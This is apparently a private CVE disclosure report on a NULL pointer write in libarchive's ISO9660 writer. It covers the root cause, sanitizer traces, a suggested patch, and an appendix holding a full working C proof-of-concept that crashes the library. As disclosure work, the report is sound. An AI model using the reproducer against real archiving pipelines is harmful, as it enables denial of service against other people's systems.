
# CVE Submission Report #2 — libarchive ISO9660 writer NULL pointer **write** in `set_directory_record_rr()` (Rock Ridge "SL" generator)

> **Private disclosure notice.** This report is intended for the libarchive
> security team (`security@libarchive.de`) and GitHub *Private** Vulnerability
> **Report* only. Per libarchive `SECURITY.md`, do **not** open a public issue.
> Requested embargo window: 90 days.
>
> This is the **second of two separate reports**; the other covers a NULL
> **read** in `set_directory_record()`. They are independent bugs (proof
> below) and should receive separate CVE IDs.

---

## Title (for the report form)

NULL pointer **write** (CWE-476) in libarchive ISO9660 writer's `set_directory_record_rr()` Rock Ridge "SL" generator — off-by-one between two space-reservation checks; commit `e8d1caf9` (2026-06-07) attempted a fix in the same function but left this path open

## Summary

When emitting the Rock Ridge "SL" (symbolic link) System Use field, the code
must decide whether the remaining component text continues into the next
directory record (CONTINUE flag). There are three space checks in this path,
and two of them disagree by exactly one byte:

| where | condition | space needed to proceed |
| --- | --- | --- |
| before entering the SL block | `if (extra_space(&ctl) < 12)` | **≥ 12** |
| `while` loop guard | `while (*sl && sllen + 11 < slmax)` | **≥ 12** |
| before allocating the next record (CONTINUE round) | `if (extra_space(&ctl) < 11)` | **≥ 11** ← inconsistent |

When the System Use Area has **exactly 11 bytes** remaining:

- the CONTINUE-round check `< 11` is false, so **no new record**** is
****allocated** and `slmax` stays 11;
- the `while` guard `sllen + 11 < slmax` evaluates `0 + 11 < 11` = false, so
the loop body **never runs** — and `cf` (the pointer to the CONTINUE flag
byte, only assigned inside that loop) stays at its initialized value
**NULL**;
- `*sl` is still non-empty (the link has remaining components), so the
CONTINUE branch executes:

```c
if (*sl) {
        length = 5 + sllen;
        if (bp != NULL)
                *cf |= 0x01;        /* <-- cf == NULL -> WRITE to address 0 */
```

`bp` is non-NULL, so the guard passes and the process performs a **write**** to
****address **`0x00000000` → immediate `SIGSEGV` inside `archive_write_close()`.

## Affected versions

- **Dynamically verified:** release **v3.7.5** and current master
`79c571f8` (2026-10-21) — both crash, on both x86\_64 and i386.
  - master: crash at `archive_write_set_format_iso9660.c:3146`
  - v3.7.5: crash at `archive_write_set_format_iso9660.c:3156` (line drift only)
- **v3.6.2:** this reproducer does *not* trigger there (a gdb conditional
breakpoint `cf == 0` never fires — the input never reaches the defective
state). We deliberately do **not** claim 3.6.2 is unaffected: the three
threshold checks in question are byte-identical across v3.6.2 / v3.7.5 /
master.
- **Relevant upstream history:** commit `e8d1caf9` (2026-06-07,
"iso9660: Reserve more space in record to avoid null deref") already
tried to fix a NULL deref **in this same function**, but only raised the
pre-loop reservation `< 7` → `< 12`; it left the CONTINUE-round `< 11`
untouched, and `git tag --contains e8d1caf9` returns **empty** — it is in
no release. Consequently the latest release **v3.7.5 has neither**** the
****partial fix nor the guard proposed below.**

## Steps to reproduce

Build (against a clean libarchive build tree):

```sh
gcc -g -O1 -I libarchive -I . \
    poc_libarchive_iso9660_sl_null_write.c \
    ./.libs/libarchive.a -lz -lbz2 -llzma -lzstd -lpthread -ldl -o poc
./poc                        # -> Segmentation fault
```

### Observed output — x86\_64, **no sanitizers** (master `79c571f8`)

```
headers done, calling archive_write_close() ...
EXIT=139                     # 128 + 11 = SIGSEGV
```

This is not a sanitizer artifact: a plain build genuinely faults.

### Observed output — i386, ASAN+UBSAN (master)

```
../libarchive/archive_write_set_format_iso9660.c:3146:6: runtime error:
    store to null pointer of type 'unsigned char'
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior ...iso9660.c:3146:6
==ERROR: AddressSanitizer: SEGV on unknown address 0x00000000
The signal is caused by a WRITE memory access.
    #0 set_directory_record_rr      archive_write_set_format_iso9660.c:3146
    #1 set_directory_record                                 ...:3554
    #2 _write_directory_descriptors                         ...:4386
    #3 write_directory_descriptors                          ...:4418
    #4 iso9660_close                                        ...:2073
    #5 _archive_write_close                                 archive_write.c:659
```

UBSAN independently reports `store to null pointer` before ASAN reports the
SEGV — two sanitizers, one conclusion.

### gdb state at the fault (identical on master and v3.7.5)

```
(gdb) p sllen      -> 0
(gdb) p slmax      -> 11
(gdb) p cf         -> (nil)
(gdb) p cl         -> (nil)
(gdb) p bp         -> 0x...a60        (non-NULL, so `if (bp != NULL)` passes)
```

`slmax == 11` is the off-by-one made visible: the loop never entered, `cf`
was never assigned.

## Root cause

See the three-check table in the Summary. The genuine inconsistency is
between the `while` guard (which requires ≥ 12 bytes of room) and the
CONTINUE-round reservation check (which proceeds at ≥ 11). The 11-byte gap
is reachable when the entries written before the symlink pad the System Use
Area of a directory record to exactly 11 remaining bytes.

A single entry can never reach that padding state — the reproducer uses
**six** entries acting together (a 128-subset sweep over the entry set shows
only masks 126 and 127 crash; each of entries 1–6 is necessary). This is
also why naive single-parameter fuzzing sweeps return zero hits.

## Suggested fix

Either align the CONTINUE-round check with the other two:

```c
-        if (extra_space(&ctl) < 11)
+        if (extra_space(&ctl) < 12)
                 bp = extra_next_record(&ctl, 11);
```

or (more defensive, and what we verified) guard the store:

```c
-        if (bp != NULL)
+        if (bp != NULL && cf != NULL)
                 *cf |= 0x01;
```

The guard variant was applied locally and verified: this PoC no longer
crashes, and — importantly — the NULL-**read** bug in
`set_directory_record()` (separate report) is unaffected by it.

## Independence proof (patch cross-test)

With only the `cf != NULL` guard applied and libarchive rebuilt:

| PoC | result |
| --- | --- |
| this report's PoC | **no crash** — fix works |
| the other report's PoC (NULL read at `:3477`) | **still SIGSEGV** — unaffected |

And symmetrically, the other report's walker-level fix does not affect this
crash. Two separate defects in two separate functions → **two separate**** CVE
****IDs requested**.

## Impact

Denial of Service (CWE-476). A NULL write at a fixed address 0 — no control
over the written value or address beyond `|= 0x01` at 0, no read/write
primitive, no confidentiality/integrity impact.

Requires an application to write an ISO9660 image containing a crafted
multi-entry sequence that pads a directory record's System Use Area to
exactly 11 bytes before a symlink entry — a stricter precondition than
Report #1, hence slightly lower attacker-model realism, but any pipeline
that archives attacker-influenced file trees (with symlinks, xattrs, sparse
entries) into ISO with Rock Ridge enabled is in scope.

CVSS 3.1 estimate: `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` ≈ **7.5**, or
`AC:H` = 5.9 if the multi-entry precondition is deemed hard.

---

## Appendix — full PoC source (`poc_libarchive_iso9660_sl_null_write.c`)

The reproducer uses only public libarchive API calls. It was derived from a
libFuzzer crash sample by automated delta-debugging minimization
(6884 → 2937 bytes) and then translated into a readable C program; the
six-entry structure below is the verified minimal set.

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <archive.h>
#include <archive_entry.h>

static ssize_t write_cb(struct archive *a, void *cd, const void *buf, size_t n)
{
	(void)a; (void)cd; (void)buf;
	return (ssize_t)n;
}

static void emit_1(struct archive *a)
{
	struct archive_entry *e;
	int rc;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/acck.dfkfab.adg.....hhhhhhhhdhhhhhhhhhhhhf.be.n.......ocefpkjcfb.i..me..mnmj..acfbinnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnnb....eeplebjbj.bdgaibb.......kefjgnelnlcabaajeaabcke..hiiibnnnnnnnnnnlnnnpnnnnnnnnnnn");
	archive_entry_set_mode(e, S_IFLNK | 06415);
	archive_entry_set_uid(e, 218959117);
	archive_entry_set_gid(e, 218959117);
	archive_entry_set_nlink(e, 2);
	archive_entry_set_mtime(e, (time_t)4294967296, 218959117);
	archive_entry_set_size(e, 13);
	archive_entry_copy_symlink(e, "\015\015\015\301\377\260ghijklmd5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as\015");
	archive_entry_copy_hardlink(e, "\015\015\015\015\015\015\015\015\015\015\015\015\301\377");
	archive_entry_xattr_add_entry(e, "a", "", 0);
	archive_entry_xattr_add_entry(e, "a", "d", 1);
	archive_entry_sparse_add_entry(e, 208787, 398576);
	archive_entry_sparse_add_entry(e, 526673, 88436);
	archive_entry_acl_add_entry(e, ARCHIVE_ENTRY_ACL_TYPE_ACCESS,
	    59, ARCHIVE_ENTRY_ACL_GROUP, 20, "s\223");

	rc = archive_write_header(a, e);
	archive_entry_free(e);
	if (rc == ARCHIVE_OK) {
		char data[48];
		int k;
		for (k = 0; k < 48; k++)
			data[k] = (char)(k ^ 0x5a);
		archive_write_data(a, data, 48);
	}
}

static void emit_2(struct archive *a)
{
	struct archive_entry *e;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/jbj.baohkoagchocai.ecafekiabcabdfkdkohppppppppenjpfdnnnp...afddgaibbeadlebjbj.baohkoagchpppppppppihpjfkgkbee.mn.deea.dplb.ffjif.ebab.aohkoagchocai.ecafeekiabcabdfkdkohpppppplebjb.acck.dfkfab.adgcla.ece.dca.ho");
	archive_entry_set_mode(e, S_IFBLK | 04507);
	archive_entry_set_uid(e, 2850701269);
	archive_entry_set_gid(e, 2077818170);
	archive_entry_set_nlink(e, 3);
	archive_entry_set_mtime(e, (time_t)4294967295, 863198797);
	archive_entry_set_size(e, 16);
	archive_entry_copy_hardlink(e, "{\343S\256Y\226\203T\310Q\307$\317\035\004}\204MSCpubhi\266klmnopa");
	archive_entry_xattr_add_entry(e, "gggggggg", "gggg\305\343ggggggggggggggggggggggggeed\002", 34);

	archive_write_header(a, e);
	archive_entry_free(e);
}

static void emit_3(struct archive *a)
{
	struct archive_entry *e;
	int rc;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/.....aefjgnelnlcabaajeaabcke..hiiibnnnnnnnnnnlnnnpnnnnnnnnnnnnnnnnnnnnnnnnp...afddgaibbeadlebjbj.......ocefpkjcfb.i..me..mnmj.");
	archive_entry_set_mode(e, S_IFCHR | 03442);
	archive_entry_set_uid(e, 148183105);
	archive_entry_set_gid(e, 675844365);
	archive_entry_set_nlink(e, 2);
	archive_entry_set_mtime(e, (time_t)4294967296, 218959117);
	archive_entry_set_size(e, 13);
	archive_entry_copy_hardlink(e, "\015\015\015\015\015\015\015\015\015\015\015[\015\015");
	archive_entry_xattr_add_entry(e, "\015\015\015\277\015\015\015\015\015\015\015\015\015\015", "\015\015\015\015\015\015\015\015\015\015\015\015\015\015", 14);
	archive_entry_sparse_add_entry(e, 855309, 855309);

	rc = archive_write_header(a, e);
	archive_entry_free(e);
	if (rc == ARCHIVE_OK) {
		char data[13];
		int k;
		for (k = 0; k < 13; k++)
			data[k] = (char)(k ^ 0x5a);
		archive_write_data(a, data, 13);
	}
}

static void emit_4(struct archive *a)
{
	struct archive_entry *e;
	int rc;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/nnnnnp...afddgaibbeadlebjbj.bnnnnnnnb....eeplebjbj.bdgaibbea.dplb.ffjif.ebab.hpae.mn.defedepgkpppppppfgibeepnnb....eeplebjbj.bdgaibbea.dplb.ffjippppppppaknjgeohjpfdabcabd.baohkoagchocai.nc.dplb.ffjif.ebab.hp");
	archive_entry_set_mode(e, S_IFREG | 05124);
	archive_entry_set_uid(e, 1751457900);
	archive_entry_set_gid(e, 1634558468);
	archive_entry_set_nlink(e, 3);
	archive_entry_set_mtime(e, (time_t)255, 17068901);
	archive_entry_set_size(e, 100);
	archive_entry_copy_hardlink(e, "\003\023d*\237^\366\347J\377\377");

	rc = archive_write_header(a, e);
	archive_entry_free(e);
	if (rc == ARCHIVE_OK) {
		char data[63];
		int k;
		for (k = 0; k < 63; k++)
			data[k] = (char)(k ^ 0x5a);
		archive_write_data(a, data, 63);
	}
}

static void emit_5(struct archive *a)
{
	struct archive_entry *e;
	int rc;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/pppfgi");
	archive_entry_set_mode(e, S_IFLNK | 02524);
	archive_entry_set_uid(e, 858721549);
	archive_entry_set_gid(e, 218959297);
	archive_entry_set_nlink(e, 1);
	archive_entry_set_mtime(e, (time_t)100, 894710575);
	archive_entry_set_size(e, 59);
	archive_entry_copy_symlink(e, "\024\360\001as\223;\346\024\360\001\030\011QaAYte\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015[\015\015\015\015\015\015\015\277\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\015\301\377\260cdefghid5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as\015\015\015\015\015\015\015\015\015\015\015\301\377\260bcdefghd5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as snow;\012And everywh~ere thaM tary weot0\012The lamb\004 \003\001\004seed\012\003\023d*\237^\366\347J\377\377\377\377\377\377\377\377\377\377\377\377\377\377\377UTF-89\301\377d5T3/\015\015\015\015\015\301\377\260fghijkld5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as s\012The lamb\004 \003\001\004seee as\015\015\015\015\015\015\015\015\015\015\015\015\015\015\301\377\260lmnopabd5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as snow;\012And everywh~ere thaM tary weot0\012The lamb\004 \003\001\004seed\012\003\023d*\237^\366\347J\377\377\377\377\377\377\377\377\377\377\377\377\377\377\377UTF-89\301\377d5T3/\015\015\015\015\015\301\377\260pabcdefd5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte as snow;\012And everywh\237\237\237\237\237\237\237\237\237\237\237\237\237\237\237\237\237\020\310\032\347\315\377\371\271V\025\304*^\366\347J9\301\377d5T3e lamb\004 \003\001\004ste as snow;\012And everywh~ere that Mary  snow;\012And everywh~ere thaM tary weot0t0\012The lamb\004 \003\001\004seed\012\003\023d*\237^\366\347J\377\377\377\377\377\377\377\377\377\377\377\377\377\377\377UTF-89\301\377d5T3/\015\015\015\015\015\301\377\260bcdefghd5T3/\223;\346\024\360\001\030\011QaAYte as\223;\346\024\360\001\030\011QaAYte\015\015\015\015\015\015\015\015\015\015\015\01");
	archive_entry_sparse_add_entry(e, 0, 100);
	archive_entry_sparse_add_entry(e, 275247, 779796);
	{ const char mm[] = "\030\011QaAYte ";
	  archive_entry_copy_mac_metadata(e, mm, sizeof(mm) - 1); }

	rc = archive_write_header(a, e);
	archive_entry_free(e);
	if (rc == ARCHIVE_OK) {
		char data[51];
		int k;
		for (k = 0; k < 51; k++)
			data[k] = (char)(k ^ 0x5a);
		archive_write_data(a, data, 51);
	}
}

static void emit_6(struct archive *a)
{
	struct archive_entry *e;

	e = archive_entry_new();
	if (e == NULL)
		return;
	archive_entry_copy_pathname(e, "nnnnnnabaannng/gaibbeadnn");
	archive_entry_set_mode(e, S_IFLNK | 06415);
	archive_entry_set_uid(e, 218959117);
	archive_entry_set_gid(e, 3254759424);
	archive_entry_set_nlink(e, 1);
	archive_entry_set_mtime(e, (time_t)0, 0);
	archive_entry_set_size(e, 53);
	archive_entry_copy_symlink(e, "abcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopabcdefghijklmnopa");
	{ const char mm[] = "";
	  archive_entry_copy_mac_metadata(e, mm, sizeof(mm) - 1); }
	archive_entry_acl_add_entry(e, ARCHIVE_ENTRY_ACL_TYPE_ACCESS,
	    0, ARCHIVE_ENTRY_ACL_USER, 0, "a");

	archive_write_header(a, e);
	archive_entry_free(e);
}

int main(void)
{
	struct archive *a;

	a = archive_write_new();
	if (a == NULL)
		return 2;
	archive_write_set_format_iso9660(a);
	archive_write_add_filter_none(a);
	archive_write_set_option(a, "iso9660", "joliet", "long");
	archive_write_set_option(a, "iso9660", "!joliet", NULL);
	archive_write_set_option(a, "iso9660", "rockridge", "1");
	archive_write_set_option(a, "iso9660", "iso-level", "4");
	if (archive_write_open(a, NULL, NULL, write_cb, NULL) != ARCHIVE_OK) {
		fprintf(stderr, "open: %s\n", archive_error_string(a));
		return 2;
	}
	emit_1(a);
	emit_2(a);
	emit_3(a);
	emit_4(a);
	emit_5(a);
	emit_6(a);
	printf("headers done, calling archive_write_close() ...\n");
	fflush(stdout);
	archive_write_close(a);
	archive_write_free(a);
	printf("no crash (unexpected)\n");
	return 0;
}
```

---

*Reporter notes: discovered through targeted 32-bit differential fuzzing** of
**the ISO9660 writer harness, minimized with a same-crash-oracle** delta
**debugger, then translated to the public-API reproducer above. Full** evidence
**(ASAN/UBSAN traces on master and v3.7.5, gdb variable dumps, the** v3.6.2
**negative result, and provenance of upstream commit *`e8d1caf9`*) is** available
**on request.*
